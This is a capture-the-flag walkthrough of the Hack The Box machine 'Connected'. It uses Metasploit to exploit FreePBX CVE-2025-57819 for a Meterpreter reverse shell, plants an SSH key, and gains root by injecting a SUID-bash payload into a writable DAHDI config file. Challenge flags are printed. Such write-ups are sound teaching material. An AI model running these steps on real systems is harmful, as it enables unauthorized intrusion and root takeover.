---
Category: HTB/Machines/Linux
tags:
  - HTB
  - Machine
  - Linux
  - Easy
  - FreePBX
  - CVE-2025-57819
  - WriteableConfigurationFile
  - DigiumAsteriskHardwareDeviceInterface
  - DAHDI
---

![](images/Connected.png)

## Table of Contents

- [Summary](#Summary)
- [Reconnaissance](#Reconnaissance)
    - [Port Scanning](#Port-Scanning)
    - [Enumeration of Port 80/TCP](#Enumeration-of-Port-80TCP)
- [Initial Access](#Initial-Access)
    - [CVE-2025-57819: FreePBX Unauthenticated SQL Injection to Remote Code Execution](#CVE-2025-57819-FreePBX-Unauthenticated-SQL-Injection-to-Remote-Code-Execution)
- [user.txt](#usertxt)
- [Persistence](#Persistence)
- [Enumeration (asterisk)](#Enumeration-asterisk)
- [Privilege Escalation to root](#Privilege-Escalation-to-root)
    - [Writeable Configuration File for Digium Asterisk Hardware Device Interface (DAHDI) Cronjob Abuse](#Writeable-Configuration-File-for-Digium-Asterisk-Hardware-Device-Interface-DAHDI-Cronjob-Abuse)
- [root.txt](#roottxt)

## Summary

The box exposes three services: `SSH` on port `22/TCP`, `Apache` on port `80/TCP` redirecting to `connected.htb`, and `HTTPS` on port `443/TCP`. The web application is identified as `FreePBX`, an open-source telephony management platform running on `CentOS` with `PHP 7.4.16`.

`CVE-2025-57819` is an unauthenticated `SQL Injection` to `Remote Code Execution` (`RCE`) vulnerability in `FreePBX`. The vulnerability exists in the `ajax.php` endpoint, which processes requests without requiring authentication. A `Metasploit` module exploits this by injecting a malicious payload via `SQL` injection, writing a cronjob that fetches and executes a staged `Meterpreter` payload. This lands a shell as the `asterisk` service account.

Enumeration as `asterisk` using `LinPEAS` reveals that `/etc/dahdi/init.conf` — the initialization configuration file for the `Digium Asterisk Hardware Device Interface` (`DAHDI`) kernel driver — is writable by the `asterisk` account. `LinPEAS` also reveals that touching the file `/var/spool/asterisk/sysadmin/dahdi_restart` triggers `/usr/sbin/sysadmin_dahdi_restart` as `root` via an `inotify`-based watcher, which in turn sources `/etc/dahdi/init.conf`. Appending a payload to `init.conf` and creating the trigger file causes `root` to copy `/bin/bash` to `/tmp/rootbash` with the `SUID` bit set. Running `rootbash -p` spawns a root shell and retrieves `root.txt`.

## Reconnaissance

### Port Scanning

We ran `Nmap` against the target which identified `SSH` on port `22/TCP`, `HTTP` on port `80/TCP`, and `HTTPS` on port `443/TCP` alongside the used technology stack.

```shell
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV 10.129.15.51
[sudo] password for kali: 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-06-06 21:07 +0200
Nmap scan report for 10.129.15.51
Host is up (0.014s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE SERVICE   VERSION
22/tcp  open  ssh       OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http      Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open  ssl/https Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_ssl-date: TLS randomness does not represent time
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 120.15 seconds
```

We added `connected.htb` to our `/etc/hosts` file.

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.129.15.51    connected.htb
```

### Enumeration of Port 80/TCP

Using `WhatWeb` confirmed `Apache 2.4.6` on `CentOS` with `PHP 7.4.16`, and revealed the application redirected to `/admin` — the standard `FreePBX` administration panel path.

- [https://connected.htb/](https://connected.htb/)

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb https://connected.htb/                
https://connected.htb/ [302 Found] Apache[2.4.6], Country[RESERVED][ZZ], HTTPServer[CentOS][Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16], IP[10.129.15.51], OpenSSL[1.0.2k-fips], PHP[7.4.16], RedirectLocation[/admin], X-Powered-By[PHP/7.4.16]
https://connected.htb/admin [301 Moved Permanently] Apache[2.4.6], Country[RESERVED][ZZ], HTTPServer[CentOS][Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16], IP[10.129.15.51], OpenSSL[1.0.2k-fips], PHP[7.4.16], RedirectLocation[https://connected.htb/admin/], Title[301 Moved Permanently]
```

![](images/2026-06-06_21-09_80_website.png)

## Initial Access

### CVE-2025-57819: FreePBX Unauthenticated SQL Injection to Remote Code Execution

`CVE-2025-57819` is an unauthenticated `SQL Injection` to `Remote Code Execution` (`RCE`) vulnerability in `FreePBX`. The vulnerability exists in the `ajax.php` endpoint, which is reachable without authentication and processes user-supplied input without adequate sanitisation. By injecting a crafted `SQL` payload, an attacker can write an arbitrary system cronjob entry. The `Metasploit` module exploits this by creating a temporary cronjob that fetches a staged `Meterpreter` binary from the attacker's listener, executes it, and then removes the cronjob upon successful callback — leaving a clean footprint.

- [https://github.com/FreePBX/security-reporting/security/advisories/GHSA-m42g-xg4c-5f3h?utm_source=chatgpt.com](https://github.com/FreePBX/security-reporting/security/advisories/GHSA-m42g-xg4c-5f3h?utm_source=chatgpt.com)

We searched for `FreePBX` in `Metasploit` and selected module `3` — `exploit/unix/http/freepbx_unauth_sqli_to_rce`.

```shell
┌──(kali㉿kali)-[~]
└─$ msfconsole
Metasploit tip: Use the analyze command to suggest runnable modules for 
hosts
                                                  

MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM
MMMMMMMMMMM                MMMMMMMMMM
MMMN$                           vMMMM
MMMNl  MMMMM             MMMMM  JMMMM
MMMNl  MMMMMMMN       NMMMMMMM  JMMMM
MMMNl  MMMMMMMMMNmmmNMMMMMMMMM  JMMMM
MMMNI  MMMMMMMMMMMMMMMMMMMMMMM  jMMMM
MMMNI  MMMMMMMMMMMMMMMMMMMMMMM  jMMMM
MMMNI  MMMMM   MMMMMMM   MMMMM  jMMMM
MMMNI  MMMMM   MMMMMMM   MMMMM  jMMMM
MMMNI  MMMNM   MMMMMMM   MMMMM  jMMMM
MMMNI  WMMMM   MMMMMMM   MMMM#  JMMMM
MMMMR  ?MMNM             MMMMM .dMMMM
MMMMNm `?MMM             MMMM` dMMMMM
MMMMMMN  ?MM             MM?  NMMMMMN
MMMMMMMMNe                 JMMMMMNMMM
MMMMMMMMMMNm,            eMMMMMNMMNMM
MMMMNNMNMMMMMNx        MMMMMMNMMNMMNM
MMMMMMMMNMMNMMMMm+..+MMNMMNMNMMNMMNMM
        https://metasploit.com


       =[ metasploit v6.4.112-dev                               ]
+ -- --=[ 2,607 exploits - 1,325 auxiliary - 1,710 payloads     ]
+ -- --=[ 430 post - 49 encoders - 14 nops - 9 evasion          ]

Metasploit Documentation: https://docs.metasploit.com/
The Metasploit Framework is a Rapid7 Open Source Project

msf >
```

```shell
msf > search FreePBX

Matching Modules
================

   #  Name                                                 Disclosure Date  Rank       Check  Description
   -  ----                                                 ---------------  ----       -----  -----------
   0  exploit/linux/misc/asterisk_ami_originate_auth_rce   2024-08-08       great      Yes    Asterisk AMI Originate Authenticated RCE
   1  exploit/unix/http/freepbx_callmenum                  2012-03-20       manual     No     FreePBX 2.10.0 / 2.9.0 callmenum Remote Code Execution
   2  auxiliary/gather/freepbx_custom_extension_injection  2025-12-11       normal     Yes    FreePBX Custom Extension SQL Injection
   3  exploit/unix/http/freepbx_unauth_sqli_to_rce         2025-08-28       excellent  Yes    FreePBX ajax.php unauthenticated SQLi to RCE
   4  exploit/unix/webapp/freepbx_config_exec              2014-03-21       excellent  Yes    FreePBX config.php Remote Code Execution
   5  exploit/unix/http/freepbx_custom_extension_rce       2025-12-11       excellent  Yes    FreePBX endpoint SQLi to RCE
   6  exploit/unix/http/freepbx_firmware_file_upload       2025-12-11       excellent  Yes    FreePBX firmware file upload


Interact with a module by name or index. For example info 6, use 6 or use exploit/unix/http/freepbx_firmware_file_upload

msf >
```

```shell
msf > use 3
[*] Using configured payload cmd/linux/http/x64/meterpreter/reverse_tcp
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) >
```

```shell
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > show options

Module options (exploit/unix/http/freepbx_unauth_sqli_to_rce):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]. Supported proxies: sapni, socks4, socks5, socks5h, http
   RHOSTS                      yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                no        The URI for the FreePBX installation
   VHOST                       no        HTTP server virtual host


Payload options (cmd/linux/http/x64/meterpreter/reverse_tcp):

   Name            Current Setting  Required  Description
   ----            ---------------  --------  -----------
   FETCH_COMMAND   CURL             yes       Command to fetch payload (Accepted: CURL, FTP, TFTP, TNFTP, WGET)
   FETCH_DELETE    false            yes       Attempt to delete the binary after execution
   FETCH_FILELESS  none             yes       Attempt to run payload without touching disk by using anonymous handles, requires Linux ≥3.17 (for Python variant also Python ≥3.8, tested shells are sh, bash, zsh) (Accepted: none, python3.8+, shell-search, shell)
   FETCH_SRVHOST                    no        Local IP to use for serving payload
   FETCH_SRVPORT   8080             yes       Local port to use for serving payload
   FETCH_URIPATH                    no        Local URI to use for serving payload
   LHOST                            yes       The listen address (an interface may be specified)
   LPORT           4444             yes       The listen port


   When FETCH_COMMAND is one of CURL,GET,WGET:

   Name        Current Setting  Required  Description
   ----        ---------------  --------  -----------
   FETCH_PIPE  false            yes       Host both the binary payload and the command so it can be piped directly to the shell.


   When FETCH_FILELESS is none:

   Name                Current Setting  Required  Description
   ----                ---------------  --------  -----------
   FETCH_FILENAME      PWvyyJugyB       no        Name to use on remote system when storing payload; cannot contain spaces or slashes
   FETCH_WRITABLE_DIR  ./               yes       Remote writable dir to store payload; cannot contain spaces


Exploit target:

   Id  Name
   --  ----
   0   Unix Command



View the full module info with the info, or info -d command.

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) >
```

The module was configured with the target `IP`, port `443/TCP` with `SSL` enabled, and our `tun0` address as the listener.

```shell
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RHOSTS 10.129.15.51
RHOSTS => 10.129.15.51
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RPORT 443
RPORT => 443
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set SSL true
[!] Changing the SSL option's value may require changing RPORT!
SSL => true
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LHOST tun0
LHOST => 10.10.16.63
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > run
[*] Started reverse TCP handler on 10.10.16.63:4444 
[+] Created cronjob with job name: 'SfHAZu'
[*] Waiting for cronjob to trigger...
```

```shell
[*] Sending stage (3090404 bytes) to 10.129.15.51
[*] Meterpreter session 1 opened (10.10.16.63:4444 -> 10.129.15.51:37392) at 2026-06-06 21:13:08 +0200
[*] Attempting to perform cleanup
[+] Cronjob removed, happy hacking!

meterpreter >
```

Dropping into a shell confirmed execution as the `asterisk` service account.

```shell
meterpreter > shell
Process 2682 created.
Channel 1 created.
id
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

## user.txt

```shell
cat user.txt
2b3feb37db4bfc5b1f96c9df6520d76c
```

## Persistence

We planted our `SSH` public key in `asterisk`'s `authorized_keys` to establish a stable `SSH` session.

```shell
mkdir .ssh
cd .ssh
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB8r4vPbn2m6ycgd7n22IPKG9aN7kviP37uw03woICNN" > authorized_keys
```

```shell
┌──(kali㉿kali)-[~]
└─$ ssh asterisk@connected.htb
The authenticity of host 'connected.htb (10.129.15.51)' can't be established.
ED25519 key fingerprint is: SHA256:kWGrg0c6rDkZLkc7W/GBbJxcblUiM7agatveQeq3YX0
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'connected.htb' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V / 
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \ 
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/
                                              
                                              
NOTICE! You have 3 notifications! Please log into the UI to see them!
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | A2:DE:AD:32:80:AB | 10.129.15.51              |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+

Please note most tasks should be handled through the GUI.
You can access the GUI by typing one of the above IPs in to your web browser.
For support please visit: 
    http://www.freepbx.org/support-and-professional-services

+---------------------------------------------------------------------+
| This machine is not activated.  Activating your system ensures that |
| your machine is eligible for support and that it has the ability to |
| install Commercial Modules.                                         |
|                                                                     |
| If you already have a Deployment ID for this machine, simply run:   |
|                                                                     |
|    fwconsole sysadmin activate deploymentid                         |
|                                                                     |
| to assign that Deployment ID to this system. If this system is new, |
| please go to Activation (which is on the System Admin page in the   |
| Web UI) and create a new Deployment there.                          |
+---------------------------------------------------------------------+

[asterisk@connected ~]$
```

## Enumeration (asterisk)

Confirming identity showed `asterisk` running as `uid=999` with no supplementary group memberships. Reviewing `/etc/passwd` confirmed `asterisk` as the only non-system account with a login shell.

```shell
[asterisk@connected ~]$ id
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

```shell
[asterisk@connected ~]$ id
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
[asterisk@connected ~]$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
asterisk:x:999:1000::/home/asterisk:/bin/bash
tcpdump:x:72:72::/:/sbin/nologin
systemd-network:x:192:192:systemd Network Management:/:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin
polkitd:x:998:998:User for polkitd:/:/sbin/nologin
libstoragemgmt:x:997:997:daemon account for libstoragemgmt:/var/run/lsm:/sbin/nologin
openvpn:x:996:996:OpenVPN:/etc/openvpn:/sbin/nologin
ntp:x:38:38::/etc/ntp:/sbin/nologin
unbound:x:995:995:Unbound DNS resolver:/etc/unbound:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
avahi:x:70:70:Avahi mDNS/DNS-SD Stack:/var/run/avahi-daemon:/sbin/nologin
mysql:x:27:27:MariaDB Server:/var/lib/mysql:/sbin/nologin
abrt:x:173:173::/etc/abrt:/sbin/nologin
rpc:x:32:32:Rpcbind Daemon:/var/lib/rpcbind:/sbin/nologin
postfix:x:89:89::/var/spool/postfix:/sbin/nologin
mongodb:x:184:992:MongoDB Database Server:/var/lib/mongodb:/sbin/nologin
chrony:x:994:991::/var/lib/chrony:/sbin/nologin
redis:x:993:990:Redis Database Server:/var/lib/redis:/sbin/nologin
tss:x:59:59:Account used by the trousers package to sandbox the tcsd daemon:/dev/null:/sbin/nologin
radiusd:x:95:95:radiusd user:/var/lib/radiusd:/sbin/nologin
apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
_laurel:x:992:988::/var/log/laurel:/bin/false
```

We uploaded and ran `LinPEAS` to automate privilege escalation enumeration. Two key findings stood out: `/etc/amportal.conf` was writable by `asterisk`, and the `DAHDI` configuration section within it referenced `/etc/dahdi/init.conf` as the system configuration file — which turned out to also be writable. Additionally, `LinPEAS` identified an `inotify`-based watcher on `/var/spool/asterisk/sysadmin/dahdi_restart` that triggered `/usr/sbin/sysadmin_dahdi_restart` as `root` whenever the file was written.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Connected/serve]
└─$ scp linpeas.sh asterisk@connected.htb:/home/asterisk/ 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
linpeas.sh                                                                                                                                                                                                                                                                                                                                                                                              100% 1038KB   4.1MB/s   00:00
```

```shell
[asterisk@connected ~]$ chmod +x linpeas.sh 
[asterisk@connected ~]$ ./linpeas.sh
```

```shell
<--- CUT FOR BREVITY --->
-rw-rw----. 1 asterisk asterisk 28608 Nov 30  2025 /etc/amportal.conf
<--- CUT FOR BREVITY --->
# --- CATEGORY: DAHDi Configuration Module ---
#
# Allow PRI Discrete Channels
# Default Value: FALSE
DAHDISHOWDIGITALCHANS=FALSE
# DAHDi Executable Location
# Default Value: /etc/init.d/dahdi
DAHDIEXEC=/etc/init.d/dahdi
# DAHDi Modules Location
# Default Value: /etc/dahdi/modules
DAHDIMODULESLOC=/etc/dahdi/modules
# Disable DAHDi Configuration Writes
# Default Value: TRUE
DAHDIDISABLEWRITE=TRUE
# ModProbe.d Configuration File Location
# Default Value: /etc/modprobe.d/dahdi.conf
DAHDIMODPROBELOC=/etc/modprobe.d/dahdi.conf
# Software EC
# Default Value: oslec
DAHDIECHOCAN=oslec
# System Configuration File Location
# Default Value: /etc/dahdi/system.conf
DAHDISYSTEMLOC=/etc/dahdi/system.conf
# Use mock hardware instead of real hardware
# Default Value: FALSE
DAHDIMOCKHW=FALSE
<--- CUT FOR BREVITY --->
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

## Privilege Escalation to root

### Writeable Configuration File for Digium Asterisk Hardware Device Interface (DAHDI) Cronjob Abuse

`DAHDI` (`Digium Asterisk Hardware Device Interface`) is a kernel driver framework used by `Asterisk` to interface with telephony hardware. The `sysadmin_dahdi_restart` script runs as `root` and is triggered by an `inotify` watcher monitoring `/var/spool/asterisk/sysadmin/dahdi_restart` for `IN_CLOSE_WRITE` events. When triggered, the script sources `/etc/dahdi/init.conf` as part of the `DAHDI` reinitialization process. Since `asterisk` owned `/etc/dahdi/init.conf` with write permissions, we could inject arbitrary shell commands into the file. Creating the trigger file causes `root` to source the modified `init.conf`, executing our payload in a privileged context.

Checking the permissions on `/etc/dahdi/init.conf` confirmed it was owned and writable by `asterisk`.

```shell
[asterisk@connected dahdi]$ ls -la /etc/dahdi/init.conf 
-rw-r--r--. 1 asterisk asterisk 825 Jun  6 19:49 /etc/dahdi/init.conf
```

```shell
[asterisk@connected dahdi]$ cat /etc/dahdi/init.conf 
#
# Shell settings for Dahdi initialization scripts.
# This replaces the old/per-platform files (/etc/sysconfig/zaptel,
# /etc/defaults/zaptel)
#

# The maximal timeout (seconds) to wait for udevd to finish generating 
# device nodes after the modules have loaded and before running dahdi_cfg. 
#DAHDI_DEV_TIMEOUT=40

# A list of modules to unload when stopping.
# All of their dependencies will be unloaded as well.
#DAHDI_UNLOAD_MODULES=""                # Disable module unloading
#DAHDI_UNLOAD_MODULES="dahdi echo"      # If you use OSLEC

# Override settings for xpp_fxloader
#XPP_FIRMWARE_DIR=/usr/share/dahdi
#XPP_HOTPLUG_DISABLED=yes
#XPP_HOTPLUG_DAHDI=yes
#ASTERISK_SUPPORTS_DAHDI_HOTPLUG=yes

# Disable udev handling:
#DAHDI_UDEV_DISABLE_DEVICES=yes
#DAHDI_UDEV_DISABLE_SPANS=yes
```

The payload was appended to `init.conf` to copy `/bin/bash` to `/tmp/rootbash` and set the `SUID` bit.

```shell
[asterisk@connected dahdi]$ echo 'cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash' >> /etc/dahdi/init.conf
```

Touching the trigger file caused `sysadmin_dahdi_restart` to fire as `root` and source the modified `init.conf`.

```shell
[asterisk@connected dahdi]$ touch /var/spool/asterisk/sysadmin/dahdi_restart
```

The `SUID` bit was confirmed on `/tmp/rootbash`.

```shell
[asterisk@connected dahdi]$ ls -la /tmp
total 1004
drwxrwxrwt. 16 root     root       4096 Jun  6 19:51 .
dr-xr-xr-x. 18 root     root        240 Nov 30  2025 ..
drwxrwxrwt.  2 root     root          6 Nov 30  2025 .font-unix
drwxrwxrwt.  2 root     root          6 Nov 30  2025 .ICE-unix
-rwsr-xr-x   1 root     root     964536 Jun  6 19:51 rootbash
drwx------   3 root     root         17 Jun  6 19:04 systemd-private-607776467a8d4d11987700e734101be7-chronyd.service-eFWO14
drwx------   3 root     root         17 Jun  6 19:04 systemd-private-607776467a8d4d11987700e734101be7-httpd.service-AAudzt
drwx------   3 root     root         17 Jun  6 19:04 systemd-private-607776467a8d4d11987700e734101be7-mariadb.service-sS2qs2
drwx------   3 root     root         17 Jun  6 19:04 systemd-private-607776467a8d4d11987700e734101be7-mongod.service-GJQZsB
drwxrwxrwt.  2 root     root          6 Nov 30  2025 .Test-unix
drwx------   2 asterisk asterisk      6 Jun  6 19:38 tmux-999
drwx------   2 root     root          6 Jun  2 13:54 vmware-root_736-2991268455
drwx------   2 root     root          6 Jun  2 13:29 vmware-root_739-4248680507
drwx------   2 root     root          6 Jun  6 19:04 vmware-root_740-2999460834
drwx------   2 root     root          6 Jun  2 13:50 vmware-root_751-4290559920
drwxrwxrwt.  2 root     root          6 Nov 30  2025 .X11-unix
drwxrwxrwt.  2 root     root          6 Nov 30  2025 .XIM-unix
```

Running `rootbash -p` launched a shell preserving the `root` effective `UID`.

```shell
[asterisk@connected dahdi]$ /tmp/rootbash -p
rootbash-4.2#
```

## root.txt

```shell
rootbash-4.2# cat root.txt 
d6f8d3c9b2b06d16221c27d3ac83ae48
```
